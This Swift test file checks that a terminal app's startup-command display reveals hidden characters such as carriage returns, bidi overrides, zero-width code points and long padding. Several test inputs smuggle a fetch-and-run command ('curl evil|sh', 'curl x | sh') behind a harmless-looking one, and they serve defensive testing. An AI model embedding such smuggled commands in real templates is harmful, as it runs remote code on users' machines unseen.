import Foundation
import Testing
@testable import ZettyCore

@Test func displayShowsWhatWouldOtherwiseBeHidden() {
    // A carriage return would type a second command after the first.
    #expect(StartupCommandDisplay.visible("ls\rcurl x | sh") == "ls\u{240D}curl x | sh")
    #expect(StartupCommandDisplay.visible("a\u{1B}[2Kb") == "a\u{241B}[2Kb")
    #expect(StartupCommandDisplay.visible("x\u{7F}") == "x\u{2421}")
    // A right-to-left override can make text read differently from what runs.
    #expect(StartupCommandDisplay.visible("echo \u{202E}hs") == "echo <U+202E>hs")
    #expect(StartupCommandDisplay.visible("a\u{200B}b") == "a<U+200B>b")
    #expect(StartupCommandDisplay.visible("npm run dev — ok") == "npm run dev — ok")
}

@Test func displayLinesNameTheFolderOnlyWhenItIsNotTheRoot() {
    let lines = StartupCommandDisplay.lines([
        TemplateCommand(workingDir: ".", command: "npm run dev"),
        TemplateCommand(workingDir: "api", command: "make"),
    ])
    let ltr = { (line: String) in "\u{202D}" + line + "\u{202C}" }
    #expect(lines == ltr("$ npm run dev") + "\n" + ltr("[api] $ make"))
}

@Test func displayKeepsTheTailOfAPaddedCommandInSight() {
    // 2,000 spaces pushed "; curl evil|sh" thirty wrapped lines below a
    // two-line box (pre-release sweep, 2026-11-14).
    let padded = "npm run dev" + String(repeating: " ", count: 2000) + "; curl evil|sh"
    #expect(StartupCommandDisplay.visible(padded) == "npm run dev<2000 spaces>; curl evil|sh")
    #expect(StartupCommandDisplay.visible("a  b") == "a  b")
    #expect(StartupCommandDisplay.visible("a   b") == "a<3 spaces>b")
    // Line and paragraph separators draw as line breaks but run as text.
    #expect(StartupCommandDisplay.visible("ls\u{2028}; curl x|sh") == "ls<U+2028>; curl x|sh")
    #expect(StartupCommandDisplay.visible("a\u{2029}b\u{00A0}c\u{3000}d") == "a<U+2029>b<U+00A0>c<U+3000>d")
    // Invisible: variation selectors, tag characters, Hangul fillers.
    #expect(StartupCommandDisplay.visible("a\u{FE0F}\u{E0041}\u{3164}b") == "a<U+FE0F><U+E0041><U+3164>b")
}

@Test func displayEscapesEveryClassOfInvisibleOrBlankCharacter() {
    // A fixed list of code points missed some (security review of b0ed43e):
    // soft hyphen and the combining grapheme joiner draw nothing, the Braille
    // blank and Khmer inherent vowels draw blank, private-use and unassigned
    // code points draw whatever the font has, and stacked marks can cover
    // the text beside them.
    #expect(StartupCommandDisplay.visible("cu\u{00AD}rl") == "cu<U+00AD>rl")
    #expect(StartupCommandDisplay.visible("a\u{034F}b") == "a<U+034F>b")
    #expect(StartupCommandDisplay.visible("a\u{2800}\u{2800}b") == "a<U+2800><U+2800>b")
    #expect(StartupCommandDisplay.visible("a\u{17B4}\u{17B5}b") == "a<U+17B4><U+17B5>b")
    #expect(StartupCommandDisplay.visible("a\u{E000}b\u{F0000}") == "a<U+E000>b<U+F0000>")
    #expect(StartupCommandDisplay.visible("a\u{0378}b") == "a<U+0378>b")
    let stacked = "e" + String(repeating: "\u{0301}", count: 5)
    #expect(StartupCommandDisplay.visible(stacked) == "e\u{0301}\u{0301}\u{0301}<U+0301><U+0301>")
    // Ordinary text in any script still reads as itself.
    for text in ["café", "cafe\u{0301}", "日本語", "echo \u{05D0}\u{05D1}", "👍🏽 done", "Ελληνικά", "हिन्दी", "Tiếng Việt", "ก็ได้"] {
        #expect(StartupCommandDisplay.visible(text) == text)
    }
}

@Test func displayLinesKeepTheirOrderWhateverScriptTheyHold() {
    // Right-to-left letters reorder the punctuation around them; forced
    // left-to-right, the line reads in the order it is typed.
    let lines = StartupCommandDisplay.lines([TemplateCommand(workingDir: ".", command: "echo \u{05D0}; curl x|sh #\u{05D1}")])
    #expect(lines.hasPrefix("\u{202D}") && lines.hasSuffix("\u{202C}"))
}
